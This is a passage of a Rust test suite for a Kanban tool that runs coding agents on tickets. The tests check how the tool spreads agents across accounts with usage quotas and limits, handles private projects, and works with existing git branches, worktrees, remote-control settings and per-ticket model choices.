        .ticket_create(&p.id, draft("Deux [ok]", &[], 5))
        .await
        .unwrap();
    h.wait_board_idle().await;
    assert_eq!(h.ticket(&b.id).column, Column::Todo);
    let pause = h.pauses().last().cloned().unwrap();
    assert_eq!(
        pause,
        json!({ "reason": "window", "minutes": 300, "pct": 97.0,
                "until": end - 600_000 + RESUME_MARGIN_MS, "accounts": ["pro", "principal"] })
    );
    // Principal's window over, the ticket goes (on Principal).
    h.pause_tick_after(3_600_000 - 600_000 + RESUME_MARGIN_MS + 1_000);
    h.wait_ticket(&b.id, "started on the first account free", |t| {
        t.column != Column::Todo
    })
    .await;
    assert_eq!(account_of_ticket(&h, &b.id).await, "principal");
    assert_eq!(h.pauses().last(), Some(&Value::Null));
}

#[tokio::test]
async fn a_ticket_waits_for_the_accounts_of_its_own_harness_alone() {
    let h = harness("tk-accounts-engines");
    let (p, _) = h.project(false).await;
    // An account of Codex beside Principal, its agents on the fake `codex app-server` (ESC-37):
    // the ticket is launched on Codex by the autopilot, and its agent reports as Claude Code's does.
    let work = Account {
        id: "work".into(),
        name: "Work".into(),
        engine: EngineId::CODEX,
        config_dir: h.dir.join("codex-work").to_string_lossy().into(),
        claude_path: crate::engine::fake_codex(),
        ..Default::default()
    };
    h.set_settings(|s| {
        s.accounts.push(work.clone());
        s.quota_pause = 95;
    });
    let end = now_ms() + 3_600_000;
    let full = Some(RateWindow {
        pct: 100.0,
        resets_at: Some(end),
    });
    h.record_usage("principal", Reading::claude((full, None)))
        .await;
    // The ticket of Claude Code waits for Principal…
    let a = h
        .core
        .ticket_create(&p.id, draft("Sur Claude [ok]", &[], 5))
        .await
        .unwrap();
    // … while the one of Codex starts on Codex's account: never on Principal, whose quota is
    // spent, nor the other way round.
    let codex = TicketDraft {
        engine: Some(Some(EngineId::CODEX)),
        ..draft("Sur Codex [ok]", &[], 5)
    };
    let b = h.core.ticket_create(&p.id, codex).await.unwrap();
    h.wait_ticket(&b.id, "to test", |t| t.column == Column::Review)
        .await;
    assert_eq!(account_of_ticket(&h, &b.id).await, "work");
    h.wait_board_idle().await;
    assert_eq!(h.ticket(&a.id).column, Column::Todo);
    assert!(h.core.project_hold(&p.id, EngineId::CLAUDE).is_some());
    assert!(h.core.project_hold(&p.id, EngineId::CODEX).is_none());
    // The status bar has the current account of each harness.
    let current = h.core.usage.lock().current.clone();
    assert_eq!(
        current.get(&EngineId::CODEX).map(String::as_str),
        Some("work")
    );
}

#[tokio::test]
async fn an_agent_waiting_on_one_account_and_a_window_over_on_the_other_pause_the_autopilot() {
    let h = harness("tk-accounts-mixed");
    let (p, _) = h.project(false).await;
    pro_first_and_out_of_quota(&h);
    // Pro's agent meets the usage limit and waits for its reset.
    let a = h
        .core
        .ticket_create(&p.id, draft("Un [ok]", &[], 5))
        .await
        .unwrap();
    h.wait_resume_planned(&a.id).await;
    let resume = h.agent_of(&a.id).resume_at.unwrap();
    // No window of Pro is known (its quota was not read): only its agent holds it back. Principal
    // is held back by its window.
    h.core.update_usage(|u| {
        let pro = u.account_mut("pro");
        pro.meters.clear();
    });
    let end = now_ms() + 3_600_000;
    h.record_usage(
        "principal",
        Reading::claude((
            Some(RateWindow {
                pct: 100.0,
                resets_at: Some(end),
            }),
            None,
        )),
    )
    .await;
    let b = h
        .core
        .ticket_create(&p.id, draft("Deux [ok]", &[], 5))
        .await
        .unwrap();
    h.wait_board_idle().await;
    assert_eq!(h.ticket(&b.id).column, Column::Todo);
    // Neither alone would say why: the window is told, until Pro's agent resumes (the first to be
    // free again), with the accounts it waits for.
    assert_eq!(
        h.pauses().last().cloned(),
        Some(json!({ "reason": "limit", "pct": null, "until": resume,
                     "accounts": ["pro", "principal"] }))
    );
    // Principal back under the threshold: a ticket goes there.
    h.record_usage(
        "principal",
        Reading::claude((
            Some(RateWindow {
                pct: 20.0,
                resets_at: Some(end),
            }),
            None,
        )),
    )
    .await;
    h.core.pause_tick();
    h.wait_ticket(&b.id, "started on Principal", |t| t.column != Column::Todo)
        .await;
    assert_eq!(account_of_ticket(&h, &b.id).await, "principal");
    assert_eq!(h.pauses().last(), Some(&Value::Null));
}

#[tokio::test]
async fn a_project_that_prefers_an_account_waits_for_it_alone() {
    let h = harness("tk-account-preferred");
    let (p, _) = h.project(false).await;
    let _pro = pro_first_and_out_of_quota(&h);
    let end = now_ms() + 3_600_000;
    h.record_usage(
        "pro",
        Reading::claude((
            Some(RateWindow {
                pct: 100.0,
                resets_at: Some(end),
            }),
            None,
        )),
    )
    .await;
    let mut project = h.core.project(&p.id).unwrap();
    project.account = "pro".into();
    h.core.update_project(project).unwrap();
    let t = h
        .core
        .ticket_create(&p.id, draft("Patienter [ok]", &[], 5))
        .await
        .unwrap();
    h.wait_board_idle().await;
    assert_eq!(h.ticket(&t.id).column, Column::Todo);
    // Principal could take it, but the project asks for Pro: the window is told, for the project
    // alone.
    let told = h
        .events
        .lock()
        .iter()
        .rev()
        .find(|e| e["type"] == "autopilotPause")
        .cloned()
        .unwrap();
    assert_eq!(told["pause"], Value::Null);
    assert_eq!(
        told["projects"],
        json!({ p.id.clone(): { "reason": "window", "minutes": 300, "pct": 100.0,
                                "until": end + RESUME_MARGIN_MS, "accounts": ["pro"] } })
    );
    // Any account again: it starts, on Principal.
    let mut project = h.core.project(&p.id).unwrap();
    project.account = String::new();
    h.core.update_project(project).unwrap();
    h.wait_ticket(&t.id, "started on any account", |t| {
        t.column != Column::Todo
    })
    .await;
    assert_eq!(account_of_ticket(&h, &t.id).await, "principal");
    let told = h
        .events
        .lock()
        .iter()
        .rev()
        .find(|e| e["type"] == "autopilotPause")
        .cloned()
        .unwrap();
    assert_eq!(
        (told["pause"].clone(), told.get("projects")),
        (Value::Null, None)
    );
}

/// Pro first and out of quota for good, then Équipe, then Principal: an agent that meets the
/// usage limit on Pro has two accounts to go on on (« Reprendre sur un autre compte… » is switched on
/// here: it is off unless the user asks).
fn pro_then_team_then_principal(h: &Harness) -> (Account, Account) {
    h.set_settings(|s| s.switch_on_limit = true);
    let pro = second_account(h);
    let team = extra_account(h, "equipe", "Équipe");
    let order = ["pro", "equipe", "principal"].map(String::from);
    h.core.reorder_claude_accounts(&order).unwrap();
    std::fs::create_dir_all(&pro.config_dir).unwrap();
    std::fs::write(Path::new(&pro.config_dir).join("fake-limit"), "").unwrap();
    (pro, team)
}

/// `account` read as used `pct` percent until in an hour.
async fn used_for_an_hour(h: &Harness, account: &str, pct: f64) {
    let window = RateWindow {
        pct,
        resets_at: Some(now_ms() + 3_600_000),
    };
    h.record_usage(account, Reading::claude((Some(window), None)))
        .await;
}

#[tokio::test]
async fn a_tickets_agent_stopped_by_the_limit_goes_on_by_itself_on_the_first_other_account_usable()
{
    let h = harness("tk-limit-switch");
    let (p, _) = h.project(false).await;
    let (pro, team) = pro_then_team_then_principal(&h);
    let t = h
        .core
        .ticket_create(&p.id, draft("Un [ok]", &[], 5))
        .await
        .unwrap();
    h.wait_ticket(&t.id, "to test", |t| t.column == Column::Review)
        .await;
    // It met the limit on Pro, and went on on Équipe, the first other one under the threshold:
    // not blocked, nothing to wait for.
    let a = h.agent_of(&t.id);
    assert_eq!(
        (a.account.as_str(), a.moved_from.as_deref(), a.resume_at),
        ("equipe", None, None)
    );
    assert_eq!(h.ticket(&t.id).blocked, None);
    let cwd = h.worktree_of(&t.id);
    assert_eq!(
        config_dirs(&h, &cwd),
        [json!(pro.config_dir), json!(team.config_dir)]
    );
    // It was sent "continue", as after a wait for the reset.
    assert_eq!(h.stdin_messages(&cwd).len(), 2);
    assert_eq!(h.last_sent(&cwd), "continue");
    assert!(h.pauses().is_empty(), "{:?}", h.pauses());
    // Pro is at its limit: nothing goes to it until it resets, whatever its windows say.
    let held = h.core.hold.lock().of("pro").limit_until;
    assert!(held.is_some_and(|until| until > now_ms()), "{held:?}");
    assert_eq!(h.core.hold.lock().of("equipe").limit_until, None);
}

#[tokio::test]
async fn an_agent_is_not_passed_back_and_forth_between_two_accounts_that_are_both_at_the_limit() {
    let h = harness("tk-limit-both");
    let (p, _) = h.project(false).await;
    let (_, team) = pro_then_team_then_principal(&h);
    // Équipe is out of quota too, and Principal is past the threshold: no account is left.
    std::fs::create_dir_all(&team.config_dir).unwrap();
    std::fs::write(Path::new(&team.config_dir).join("fake-limit"), "").unwrap();
    used_for_an_hour(&h, "principal", 100.0).await;
    let t = h
        .core
        .ticket_create(&p.id, draft("Un [ok]", &[], 5))
        .await
        .unwrap();
    // It goes from Pro to Équipe, meets the limit there, and cannot go back to Pro (at its limit
    // too): it waits for Équipe's reset.
    h.wait("it waits on Équipe", |h| {
        h.ticket(&t.id).agent_id.is_some_and(|id| {
            let a = h.agent(&id);
            a.account == "equipe" && a.resume_at.is_some() && !a.status.is_active()
        })
    })
    .await;
    let cwd = h.worktree_of(&t.id);
    h.core
        .turn_ended(
            h.ticket(&t.id).agent_id.as_deref().unwrap(),
            TurnEnd::Limited,
        )
        .await;
    assert_eq!(h.agent_of(&t.id).account, "equipe");
    assert_eq!(config_dirs(&h, &cwd).len(), 2);
    assert_eq!(h.ticket(&t.id).column, Column::Doing);
    assert_eq!(h.ticket(&t.id).blocked, None);
}

/// A ticket meets the usage limit on Pro, and its agent stays on it, waiting for the reset.
async fn a_limited_ticket_stays_on_pro(h: &Harness, p: &Project) {
    let t = h
        .core
        .ticket_create(&p.id, draft("Un [ok]", &[], 5))
        .await
        .unwrap();
    h.wait_resume_planned(&t.id).await;
    // Its turn's end is read by now, or is again here: where a move would be decided.
    let agent = h.ticket(&t.id).agent_id.unwrap();
    h.core.turn_ended(&agent, TurnEnd::Limited).await;
    let a = h.agent(&agent);
    assert_eq!((a.account.as_str(), a.moved_from.as_deref()), ("pro", None));
    assert!(a.resume_at.is_some());
    assert_eq!(h.ticket(&t.id).column, Column::Doing);
    assert_eq!(h.ticket(&t.id).blocked, None);
    assert_eq!(config_dirs(h, &h.worktree_of(&t.id)).len(), 1);
}

#[tokio::test]
async fn a_tickets_agent_waits_for_its_own_account_unless_the_user_switched_the_move_on() {
    let h = harness("tk-limit-stay-default");
    let (p, _) = h.project(false).await;
    pro_then_team_then_principal(&h);
    // The setting as a fresh install has it (the helper switched it on): nothing moves.
    h.set_settings(|s| s.switch_on_limit = Settings::default().switch_on_limit);
    assert!(!h.core.settings.read().switch_on_limit);
    a_limited_ticket_stays_on_pro(&h, &p).await;
}

#[tokio::test]
async fn a_tickets_agent_waits_for_its_own_account_when_the_move_is_turned_off() {
    let h = harness("tk-limit-stay-off");
    let (p, _) = h.project(false).await;
    pro_then_team_then_principal(&h);
    h.set_settings(|s| s.switch_on_limit = false);
    a_limited_ticket_stays_on_pro(&h, &p).await;
}

#[tokio::test]
async fn the_agent_of_a_blocked_ticket_stays_where_it_is_at_the_limit() {
    let h = harness("tk-limit-stay-blocked");
    let (p, _) = h.project(false).await;
    pro_then_team_then_principal(&h);
    // Waiting for Pro's reset first (the move is off), then on, with the ticket blocked meanwhile:
    // a blocked ticket is left as it is, as the board reads the end of a turn at the limit.
    h.set_settings(|s| s.switch_on_limit = false);
    let t = h
        .core
        .ticket_create(&p.id, draft("Un [ok]", &[], 5))
        .await
        .unwrap();
    h.wait_resume_planned(&t.id).await;
    h.set_settings(|s| s.switch_on_limit = true);
    h.core
        .edit_ticket(&t.id, |t| {
            t.blocked = Some("à reprendre à la main".into());
            Ok(())
        })
        .unwrap();
    let agent = h.ticket(&t.id).agent_id.unwrap();
    h.core.turn_ended(&agent, TurnEnd::Limited).await;
    let a = h.agent(&agent);
    assert_eq!((a.account.as_str(), a.moved_from.as_deref()), ("pro", None));
    assert!(a.resume_at.is_some());
    assert_eq!(config_dirs(&h, &h.worktree_of(&t.id)).len(), 1);
    assert_eq!(h.core.hold.lock().of("pro").limit_until, None);
}

/// P made private (« Projet privé »), « Comptes partagés à la limite » as `shared`, and the
/// accounts `own` reserved to it alone; the others serve every project (ESC-141).
fn private_with_own(h: &Harness, p: &Project, own: &[&str], shared: bool) {
    let mut project = h.core.project(&p.id).unwrap();
    project.private = true;
    project.shared_on_limit = shared;
    h.core.update_project(project).unwrap();
    // Its harness turned on for it by the user (ESC-404).
    crate::harness_scope_tests::turn_on_every_harness(h, &p.id);
    h.set_settings(|s| {
        for a in s
            .accounts
            .iter_mut()
            .filter(|a| own.contains(&a.id.as_str()))
        {
            a.projects = vec![p.id.clone()];
        }
    });
}

#[tokio::test]
async fn a_private_projects_agent_does_not_go_on_on_a_shared_account_at_the_limit() {
    let h = harness("tk-limit-private");
    let (p, _) = h.project(false).await;
    pro_then_team_then_principal(&h);
    // Pro is P's own, Équipe and Principal serve every project: it waits for Pro's reset.
    private_with_own(&h, &p, &["pro"], false);
    a_limited_ticket_stays_on_pro(&h, &p).await;
}

#[tokio::test]
async fn a_private_projects_agent_goes_on_on_a_shared_account_when_the_user_allowed_it() {
    let h = harness("tk-limit-private-allowed");
    let (p, _) = h.project(false).await;
    pro_then_team_then_principal(&h);
    private_with_own(&h, &p, &["pro"], true);
    let t = h
        .core
        .ticket_create(&p.id, draft("Un [ok]", &[], 5))
        .await
        .unwrap();
    h.wait_ticket(&t.id, "to test", |t| t.column == Column::Review)
        .await;
    assert_eq!(h.agent_of(&t.id).account, "equipe");
}

#[tokio::test]
async fn a_private_projects_agent_goes_on_on_another_account_of_its_own_at_the_limit() {
    let h = harness("tk-limit-private-own");
    let (p, _) = h.project(false).await;
    pro_then_team_then_principal(&h);
    // Pro and Équipe are both P's own: the move stays among them.
    private_with_own(&h, &p, &["pro", "equipe"], false);
    let t = h
        .core
        .ticket_create(&p.id, draft("Un [ok]", &[], 5))
        .await
        .unwrap();
    h.wait_ticket(&t.id, "to test", |t| t.column == Column::Review)
        .await;
    assert_eq!(h.agent_of(&t.id).account, "equipe");
}

#[tokio::test]
async fn a_private_projects_new_agents_stay_on_its_own_account_past_the_threshold() {
    let h = harness("tk-private-new");
    let (p, _) = h.project(false).await;
    pro_then_team_then_principal(&h);
    private_with_own(&h, &p, &["pro"], false);
    used_for_an_hour(&h, "pro", 100.0).await;
    // Past the threshold, Pro would hand its new agents to Équipe: P's stay on Pro.
    assert_eq!(
        h.core.account_for_new(&p.id, EngineId::CLAUDE).unwrap(),
        "pro"
    );
    // Allowed, or not private, they go to Équipe as any project's do.
    let mut project = h.core.project(&p.id).unwrap();
    project.shared_on_limit = true;
    h.core.update_project(project).unwrap();
    assert_eq!(
        h.core.account_for_new(&p.id, EngineId::CLAUDE).unwrap(),
        "equipe"
    );
}

#[tokio::test]
async fn a_tickets_agent_waits_when_no_other_account_is_usable() {
    let h = harness("tk-limit-stay-none");
    let (p, _) = h.project(false).await;
    pro_then_team_then_principal(&h);
    // Équipe is not signed in, Principal is past the threshold.
    h.record_usage("equipe", Reading::NotSignedIn).await;
    used_for_an_hour(&h, "principal", 100.0).await;
    a_limited_ticket_stays_on_pro(&h, &p).await;
}

#[tokio::test]
async fn a_tickets_agent_waits_when_another_account_has_an_agent_waiting_for_its_reset() {
    let h = harness("tk-limit-stay-held");
    let (p, _) = h.project(true).await;
    pro_then_team_then_principal(&h);
    used_for_an_hour(&h, "principal", 100.0).await;
    // An agent of Équipe waits for its own reset: Équipe takes nothing more.
    let waiting = crate::core_tests::agent_on(&h, &p, "equipe").await.id;
    h.core.plan_resume(&waiting, Some(now_ms() + 3_600_000));
    a_limited_ticket_stays_on_pro(&h, &p).await;
}

#[tokio::test]
async fn a_tickets_agent_stays_on_the_account_its_project_prefers() {
    let h = harness("tk-limit-stay-preferred");
    let (p, _) = h.project(false).await;
    pro_then_team_then_principal(&h);
    let mut project = h.core.project(&p.id).unwrap();
    project.account = "pro".into();
    h.core.update_project(project).unwrap();
    a_limited_ticket_stays_on_pro(&h, &p).await;
}

#[tokio::test]
async fn a_ticket_starts_when_the_account_it_would_go_to_has_a_claude_code() {
    let h = harness("tk-account-claude");
    let (p, _) = h.project(false).await;
    let pro = second_account(&h);
    // Claude Code is nowhere for the settings (so for Principal), but Pro runs one of its own.
    let own = h.core.settings.read().claude_path.clone();
    h.lose_claude();
    h.core
        .update_claude_account(Account {
            claude_path: own,
            ..pro
        })
        .unwrap();
    let t = h
        .core
        .ticket_create(&p.id, draft("Patienter [ok]", &[], 5))
        .await
        .unwrap();
    h.wait_board_idle().await;
    assert_eq!(h.ticket(&t.id).column, Column::Todo);
    // The project asks for Pro: its Claude Code is found.
    let mut project = h.core.project(&p.id).unwrap();
    project.account = "pro".into();
    h.core.update_project(project).unwrap();
    h.wait_ticket(&t.id, "started on Pro", |t| t.column != Column::Todo)
        .await;
    assert_eq!(account_of_ticket(&h, &t.id).await, "pro");
}

// ---------- tickets on an existing branch ----------

/// A branch `branch` from main with one commit that adds `file`; the project stays on main.
fn branch_with_file(repo: &Path, branch: &str, file: &str) {
    git(repo, &["switch", "-qc", branch, "main"]);
    std::fs::write(repo.join(file), format!("{branch}\n")).unwrap();
    git(repo, &["add", "-A"]);
    git(repo, &["commit", "-qm", branch]);
    git(repo, &["switch", "-q", "main"]);
}

#[tokio::test]
async fn a_ticket_names_an_existing_branch_to_take_up_or_gets_its_own() {
    let h = harness("g4-ticket-branch-draft");
    let (p, r) = h.project(false).await;
    h.set_board(&p.id, |s| s.autopilot = false);
    git(&r, &["branch", "feat/login"]);
    let create = |branch: &str, title: &str| {
        let d = TicketDraft {
            branch: branch.into(),
            ..draft(title, &[], 5)
        };
        let core = h.core.clone();
        let id = p.id.clone();
        async move { core.ticket_create(&id, d).await }
    };
    // By default the ticket's own branch, made at its start.
    let own = create("", "Sans branche").await.unwrap();
    assert_eq!(own.branch, "");
    let taking = create(" feat/login ", "Reprendre").await.unwrap();
    assert_eq!(
        (taking.key.as_str(), taking.branch.as_str()),
        ("DEM-2", "feat/login")
    );
    // A branch that is not there, an option: refused, and the key is not used up.
    for bad in ["nowhere", "origin/nowhere", "--detach", "main~1"] {
        assert!(create(bad, "Refusé").await.is_err(), "{bad}");
    }
    assert_eq!(create("", "Suivant").await.unwrap().key, "DEM-3");
    // Edited while to do: the branch changes, and can be given up.
    let edit = |branch: &str| {
        let d = TicketDraft {
            branch: branch.into(),
            ..draft("Sans branche", &[], 5)
        };
        h.core.ticket_update(&own.id, d)
    };
    assert_eq!(edit("feat/login").unwrap().branch, "feat/login");
    assert_eq!(h.ticket(&own.id).branch, "feat/login");
    assert_eq!(edit("").unwrap().branch, "");
    assert!(edit("--detach").is_err());
    assert_eq!(h.ticket(&own.id).branch, "");
}

#[tokio::test]
async fn a_ticket_cannot_take_up_the_boards_target_branch_made_edited_or_started() {
    let h = harness("fw-ticket-target-branch");
    let (p, r) = h.project(false).await;
    h.set_board(&p.id, |s| s.autopilot = false);
    git(&r, &["branch", "feat/login"]);
    // The first ticket fixes the target: the branch the project is on.
    let own = h
        .core
        .ticket_create(&p.id, draft("Sans branche", &[], 5))
        .await
        .unwrap();
    assert_eq!(h.core.project(&p.id).unwrap().board.target, "main");
    let said = "C’est la branche cible du Kanban : un agent n’y travaille pas directement.";
    let on = |branch: &str| TicketDraft {
        branch: branch.into(),
        ..draft("Sur la cible", &[], 5)
    };
    // Made on it: refused, and the key is not used up.
    let e = h.core.ticket_create(&p.id, on("main")).await.unwrap_err();
    assert_eq!(e.to_string(), said);
    assert_eq!(h.core.project(&p.id).unwrap().board.next_number, 2);
    // Edited onto it: refused, and the ticket stays as it was.
    let e = h.core.ticket_update(&own.id, on("main")).unwrap_err();
    assert_eq!(e.to_string(), said);
    assert_eq!(h.ticket(&own.id).branch, "");
    // Any other branch is taken up.
    assert_eq!(
        h.core
            .ticket_update(&own.id, on("feat/login"))
            .unwrap()
            .branch,
        "feat/login"
    );
    // The target moved onto the branch the ticket takes up: its start says so.
    h.set_board(&p.id, |s| s.target = "feat/login".into());
    h.core.ticket_start(&own.id).unwrap();
    h.wait_ticket(&own.id, "blocked", |t| t.blocked.is_some())
        .await;
    assert_eq!(h.ticket(&own.id).blocked, Some(format!("Erreur : {said}")));
    assert_eq!(git(&r, &["branch", "--list", "ticket/*"]), "");
}

#[tokio::test]
async fn a_ticket_on_an_existing_branch_works_there_and_its_validation_merges_it_like_any() {
    let h = harness("g4-ticket-branch-run");
    let (p, r) = h.project(false).await;
    branch_with_file(&r, "feat/login", "login.txt");
    let t = h
        .core
        .ticket_create(
            &p.id,
            TicketDraft {
                branch: "feat/login".into(),
                ..draft("Fichier [ok]", &[], 5)
            },
        )
        .await
        .unwrap();
    h.wait_ticket(&t.id, "to test", |t| t.column == Column::Review)
        .await;
    // Its agent works on that branch, toward the board's target; none of its own was made.
    let wt = h.agent_of(&t.id).worktree.unwrap();
    assert_eq!(
        (wt.branch.as_str(), wt.base_branch.as_str(), wt.existing),
        ("feat/login", "main", true)
    );
    assert!(!has_branch(&r, "ticket/dem-1"));
    let dir = Path::new(&wt.path);
    assert!(dir.join("login.txt").exists() && dir.join("dem-1.txt").exists());
    // Validated: squashed into main, the branch's commit and the agent's together.
    h.core.ticket_approve(&t.id).await.unwrap();
    let t = h.ticket(&t.id);
    assert_eq!(t.column, Column::Done, "{:?}", t.blocked);
    assert_eq!(t.outcome.as_deref(), Some("⤵ Mergé dans main · squash"));
    assert!(r.join("login.txt").exists() && r.join("dem-1.txt").exists());
    // Cleaned up as the board's setting says: the worktree goes. The branch was the user's before
    // the ticket: it stays, whatever the setting.
    assert!(!dir.exists());
    assert!(has_branch(&r, "feat/login"));
}

#[tokio::test]
async fn without_the_boards_cleanup_the_worktree_and_the_branch_of_a_validated_ticket_stay() {
    let h = harness("g4-ticket-branch-kept");
    let (p, r) = h.project(false).await;
    h.set_board(&p.id, |s| s.cleanup = false);
    branch_with_file(&r, "feat/login", "login.txt");
    let t = h
        .core
        .ticket_create(
            &p.id,
            TicketDraft {
                branch: "feat/login".into(),
                ..draft("Fichier [ok]", &[], 5)
            },
        )
        .await
        .unwrap();
    h.wait_ticket(&t.id, "to test", |t| t.column == Column::Review)
        .await;
    let dir = h.worktree_of(&t.id);
    assert_eq!(h.agent_of(&t.id).worktree.unwrap().branch, "feat/login");
    h.core.ticket_approve(&t.id).await.unwrap();
    assert_eq!(h.ticket(&t.id).column, Column::Done);
    assert!(dir.exists());
    assert!(has_branch(&r, "feat/login"));
}

#[tokio::test]
async fn a_ticket_on_a_branch_the_folder_or_an_agent_has_is_blocked_with_the_reason() {
    let h = harness("g4-ticket-branch-taken");
    let (p, r) = h.project(false).await;
    // The target is another branch: the folder's own is the folder's, not the board's.
    git(&r, &["branch", "release"]);
    h.set_board(&p.id, |s| {
        s.max_parallel = 3;
        s.target = "release".into();
    });
    branch_with_file(&r, "taken", "taken.txt");
    let holder = h
        .core
        .create_agent_on_branch(&p.id, "taken", None)
        .await
        .unwrap();
    let on = |branch: &str, title: &str| {
        let d = TicketDraft {
            branch: branch.into(),
            ..draft(title, &[], 5)
        };
        let core = h.core.clone();
        let id = p.id.clone();
        async move { core.ticket_create(&id, d).await.unwrap() }
    };
    let folder = on("main", "Sur la branche du dossier [ok]").await;
    let held = on("taken", "Sur la branche d'un agent [ok]").await;
    for id in [&folder.id, &held.id] {
        h.wait_ticket(id, "blocked", |t| t.blocked.is_some()).await;
    }
    // Nothing was made for either; the reasons are the ones told when an agent is asked for it.
    let blocked = h.ticket(&folder.id);
    assert_eq!((blocked.column, blocked.agent_id), (Column::Doing, None));
    assert!(
        blocked
            .blocked
            .as_deref()
            .unwrap()
            .starts_with("Erreur : C’est la branche du dossier du projet"),
        "{:?}",
        blocked.blocked
    );
    assert_eq!(
        h.ticket(&held.id).blocked,
        Some(format!(
            "Erreur : La branche « taken » est utilisée par l’agent {}, dans son worktree.",
            holder.meta.name
        ))
    );
    assert_eq!(git(&r, &["branch", "--list", "ticket/*"]), "");
}

#[tokio::test]
async fn a_ticket_started_again_takes_its_branch_back_from_its_archived_agent_unless_that_one_has_changes(
) {
    let h = harness("g4f-ticket-branch-archived");
    let (p, r) = h.project(false).await;
    h.set_board(&p.id, |s| s.autopilot = false);
    branch_with_file(&r, "feat/login", "login.txt");
    let t = h
        .core
        .ticket_create(
            &p.id,
            TicketDraft {
                branch: "feat/login".into(),
                ..draft("Fichier [ok]", &[], 5)
            },
        )
        .await
        .unwrap();
    h.core.ticket_start(&t.id).unwrap();
    h.wait_ticket(&t.id, "to test", |t| t.column == Column::Review)
        .await;
    let first = h.ticket(&t.id).agent_id.unwrap();
    let old = h.worktree_of(&t.id);
    // What it did, committed (the fake CLI only writes a file): nothing is left to lose there.
    git(&old, &["add", "-A"]);
    git(&old, &["commit", "-qm", "travail"]);
    // Its agent is archived: the ticket goes back to do, and the agent keeps its worktree, which
    // holds the branch.
    h.core.archive_agent(&first, true).await.unwrap();
    assert_eq!(h.ticket(&t.id).column, Column::Todo);
    assert!(old.exists());

    // With changes in that worktree: nothing of them is thrown away, the ticket does not start,
    // and its block says who has the branch, and what to do.
    std::fs::write(old.join("src").join("app.ts"), "const a = 9; // en cours\n").unwrap();
    h.core.ticket_start(&t.id).unwrap();
    h.wait_ticket(&t.id, "blocked", |t| t.blocked.is_some())
        .await;
    assert_eq!(
        h.ticket(&t.id).blocked,
        Some(format!(
            "Erreur : L’agent {}, archivé, garde la branche « feat/login » dans son worktree avec des changements non commités : commite-les ou supprime l’agent, puis reprends le ticket.",
            h.agent(&first).name
        ))
    );
    assert_eq!(
        std::fs::read_to_string(old.join("src").join("app.ts")).unwrap(),
        "const a = 9; // en cours\n"
    );

    // Clean, that worktree is let go of (the branch stays, it is the user's): the ticket goes on
    // with a new agent on the same branch.
    git(&old, &["checkout", "--", "src/app.ts"]);
    h.core.ticket_resume(&t.id).await.unwrap();
    h.wait_ticket(&t.id, "to test again", |t| {
        t.column == Column::Review && t.agent_id.as_deref().is_some_and(|a| a != first)
    })
    .await;
    let wt = h.agent_of(&t.id).worktree.unwrap();
    assert_eq!(
        (wt.branch.as_str(), wt.base_branch.as_str(), wt.existing),
        ("feat/login", "main", true)
    );
    assert!(has_branch(&r, "feat/login"));
    assert!(Path::new(&wt.path).join("login.txt").exists());
    assert!(h.agent(&first).archived);
    let held = git(&r, &["worktree", "list", "--porcelain"])
        .lines()
        .filter(|l| *l == "branch refs/heads/feat/login")
        .count();
    assert_eq!(held, 1);
}

#[tokio::test]
async fn a_ticket_whose_agent_was_set_apart_from_remote_control_keeps_its_next_agents_apart() {
    let h = harness("tk-remote-apart");
    let (p, _) = h.project(false).await;
    h.set_board(&p.id, |s| s.autopilot = false);
    let t = h
        .core
        .ticket_create(&p.id, draft("Fichier [ok]", &[], 5))
        .await
        .unwrap();
    // What the ticket says on the wire: set apart from Remote Control, or not.
    let apart = |h: &Harness| json!(h.ticket(&t.id))["remoteOff"] == json!(true);
    // A setting gives its agents Remote Control.
    h.remote_all(true);
    h.core.ticket_start(&t.id).unwrap();
    h.wait_ticket(&t.id, "to test", |t| t.column == Column::Review)
        .await;
    let first = h.ticket(&t.id).agent_id.unwrap();
    h.wait("its remote control", |h| h.agent(&first).remote_control)
        .await;
    assert!(!apart(&h));

    // « Désactiver le remote control » on its agent: set apart, and so is the ticket.
    h.core.set_remote_control(&first, false).await.unwrap();
    assert!(h.agent(&first).remote_off);
    assert!(apart(&h));

    // Sent back to do (its agent archived) and started again: the new agent is set apart too.
    h.core.archive_agent(&first, true).await.unwrap();
    assert_eq!(h.ticket(&t.id).column, Column::Todo);
    assert!(apart(&h));
    h.core.ticket_start(&t.id).unwrap();
    h.wait_ticket(&t.id, "to test again", |t| {
        t.column == Column::Review && t.agent_id.as_deref().is_some_and(|a| a != first)
    })
    .await;
    let second = h.ticket(&t.id).agent_id.unwrap();
    h.settle_remote().await;
    let m = h.agent(&second);
    assert!(m.remote_off && !m.remote_control);

    // Turned on by hand for that agent, the ticket is no longer apart.
    h.core.set_remote_control(&second, true).await.unwrap();
    assert!(!apart(&h));
    h.core.archive_agent(&second, true).await.unwrap();
    h.core.ticket_start(&t.id).unwrap();
    h.wait_ticket(&t.id, "to test a third time", |t| {
        t.column == Column::Review && t.agent_id.as_deref().is_some_and(|a| a != second)
    })
    .await;
    let third = h.ticket(&t.id).agent_id.unwrap();
    assert!(!h.agent(&third).remote_off);
}

#[tokio::test]
async fn a_ticket_started_with_a_model_and_an_effort_keeps_them_until_it_is_started_for_good() {
    let h = harness("tk-start-with");
    let (p, _) = h.project(false).await;
    h.set_board(&p.id, |s| s.autopilot = false);
    let t = h
        .core
        .ticket_create(&p.id, draft("Au choix [ok]", &[], 5))
        .await
        .unwrap();
    // Nothing starts meanwhile (no pass of the board comes to it): what is written on the ticket
    // can be read before its agent goes.
    let gate = h.core.board_lock.lock().await;
    let own = |h: &Harness| {
        let t = h.ticket(&t.id);
        (t.forced, t.model, t.effort)
    };
    assert_eq!(own(&h), (false, String::new(), String::new()));
    h.core
        .ticket_start_with(&t.id, Some("opus".into()), Some("max".into()))
        .unwrap();
    assert_eq!(own(&h), (true, "opus".into(), "max".into()));
    // Left out, it stays; the window's « Lancer » leaves what is there as well.
    h.core
        .ticket_start_with(&t.id, None, Some("high".into()))
        .unwrap();
    assert_eq!(own(&h), (true, "opus".into(), "high".into()));
    h.core.ticket_start(&t.id).unwrap();
    assert_eq!(own(&h), (true, "opus".into(), "high".into()));
    // Empty, it goes back to the board's, each one apart.
    h.core
        .ticket_start_with(&t.id, Some(String::new()), None)
        .unwrap();
    assert_eq!(own(&h), (true, String::new(), "high".into()));
    h.core
        .ticket_start_with(&t.id, None, Some(String::new()))
        .unwrap();
    assert_eq!(own(&h), (true, String::new(), String::new()));
    h.core
        .ticket_start_with(&t.id, Some("haiku".into()), None)
        .unwrap();
    assert_eq!(h.ticket(&t.id).column, Column::Todo);

    // Once it has started nothing is written: it is not « À faire » any more.
    drop(gate);
    h.core.schedule();
